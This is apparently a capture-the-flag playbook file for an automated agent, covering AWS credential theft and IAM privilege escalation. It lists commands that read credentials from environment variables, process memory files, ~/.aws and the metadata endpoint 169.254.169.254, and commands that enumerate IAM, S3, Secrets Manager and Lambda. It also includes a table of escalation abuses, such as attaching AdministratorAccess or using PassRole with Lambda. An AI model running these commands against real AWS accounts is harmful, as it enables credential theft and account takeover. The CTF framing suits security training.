---
id: cloud/aws-attack
title: AWS Cloud Attack & IAM Privilege Escalation
domain: cloud
tags: [aws, imds, iam, s3, lambda, ecs, ec2, sts, secretsmanager, ssrf, metadata, boto3, cloudtrail]
triggers: [aws, imds, 169.254.169.254, iam, s3, lambda, ecs, ec2, sts, access key, secret key, role, metadata]
summary: Harvest AWS credentials from env/files/IMDS, enumerate IAM/S3/Lambda/Secrets, and escalate privileges to capture cloud flags.
---
# AWS Cloud Attack & IAM Privilege Escalation

## 1. Harvest Credentials
Check all sources first:
```bash
env | rg -i 'AWS_|ACCESS_KEY|SECRET|SESSION_TOKEN|ROLE'
ls -la ~/.aws/ /root/.aws/ /app/.aws/ 2>/dev/null; cat ~/.aws/credentials ~/.aws/config 2>/dev/null
cat /proc/1/environ | tr '\0' '\n' | rg -i 'AWS_|TOKEN|KEY'
```
**IMDS** (from EC2/ECS/Lambda/container):
```bash
# IMDSv1
curl -s -m 2 http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl -s -m 2 http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>
# IMDSv2
TOKEN=$(curl -s -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600' http://169.254.169.254/latest/api/token)
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/user-data
```
- ECS task metadata: `http://169.254.170.2/v2/credentials/<id>` or `AWS_CONTAINER_CREDENTIALS_RELATIVE_URI`; EKS: `AWS_CONTAINER_CREDENTIALS_FULL_URI` / web identity token (`/var/run/secrets/eks.amazonaws.com/serviceaccount/token`).
- Decode SSM/Secrets/env: `curl -s http://169.254.169.254/latest/user-data`; check `/etc/aws`, Docker env, CI env.
- Export creds: `export AWS_ACCESS_KEY_ID=... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=... AWS_DEFAULT_REGION=...`.

## 2. Enumerate Identity & Permissions
Use `aws` CLI if installed (`which aws`), otherwise `/opt/venv/bin/python` with `boto3` (if installed), otherwise raw signed REST via Python `botocore`/manual SigV4. Try:
```bash
aws sts get-caller-identity
aws iam list-users; aws iam list-roles; aws iam list-policies --scope Local
aws iam list-attached-user-policies --user-name <u>; aws iam list-user-policies --user-name <u>
aws iam get-policy-version --policy-arn <arn> --version-id <v>   # inspect Action/Resource
aws s3 ls
aws secretsmanager list-secrets
aws ssm describe-parameters
aws lambda list-functions
aws ec2 describe-instances
aws ecs list-clusters
aws cloudtrail lookup-events --max-results 20
```
- If no CLI/boto3: `python3` can call `https://<service>.<region>.amazonaws.com/...` with SigV4 (implement signing or check `import botocore`).
- Save identity ARN, account ID, region, and full permission list to `facts.jsonl`.

## 3. Common Privilege Escalation Paths
| Permission | Abuse |
| :--- | :--- |
| `iam:CreateAccessKey` / `iam:CreateLoginProfile` | Create new keys/password for another user (self or admin) |
| `iam:AttachUserPolicy` / `PutUserPolicy` / `AttachRolePolicy` | Attach `AdministratorAccess` to self/role |
| `iam:PassRole` + `lambda:CreateFunction`/`UpdateFunctionCode` + `lambda:InvokeFunction` | Create/update Lambda with privileged role, run code to read secrets/flag |
| `iam:PassRole` + `ec2:RunInstances` | Launch EC2 with privileged role, SSH/user-data exfil |
| `sts:AssumeRole` | Assume higher-privileged role (check trust policy) |
| `s3:GetObject`/`ListBucket` | Read buckets for flags/configs/backups |
| `secretsmanager:GetSecretValue` / `ssm:GetParameter(s)` | Read secret values directly |
| `lambda:GetFunction` | Download function code/env (often contains flags/keys) |
| `ec2:Describe*` / `ecs:Describe*` | Find user-data, env vars, task definitions with secrets |

- Enumerate effective permissions with brute force only if needed: try `aws iam simulate-principal-policy` (requires permission) or call read-only APIs and note AccessDenied vs success.
- Check S3 bucket policies/ACLs for public access: `aws s3api get-bucket-acl --bucket <b>`, `get-bucket-policy`, `get-public-access-block`.
- Lambda code: `aws lambda get-function --function-name <f>` -> download `Code.Location` with `curl` -> unzip -> `rg -i 'flag|secret|key'`.
- Secrets: `aws secretsmanager get-secret-value --secret-id <id> --query SecretString --output text`; SSM: `aws ssm get-parameter --name <n> --with-decryption`.
- If only IMDS role creds: check if role can read its own secrets/S3; if not, find SSRF/other container with broader role.

## 4. Flag Hunting
- Search S3 buckets: `aws s3 ls s3://<bucket> --recursive` and `aws s3 cp s3://<bucket>/<file> -`.
- Check Secrets Manager, SSM Parameter Store, Lambda env vars, EC2 user-data, ECS task env, CloudFormation outputs, ECR images (`aws ecr list-images`, `batch-get-image`).
- Look for the challenge's flag format (e.g. `flag{...}` or a custom prefix) in any output; also check tags (`aws resourcegroupstaggingapi get-resources`).

## Pitfalls
- IMDSv2 requires PUT token; IMDSv1 may be disabled (401/403).
- Session tokens expire (often 1h); re-fetch from IMDS when expired.
- Region mismatch causes errors: read `AWS_REGION`/`AWS_DEFAULT_REGION` or IMDS `placement/region`.
- Record every credential source, account/role ARN, and flag path in `facts.jsonl`; never log full secrets into handoff memos unnecessarily.
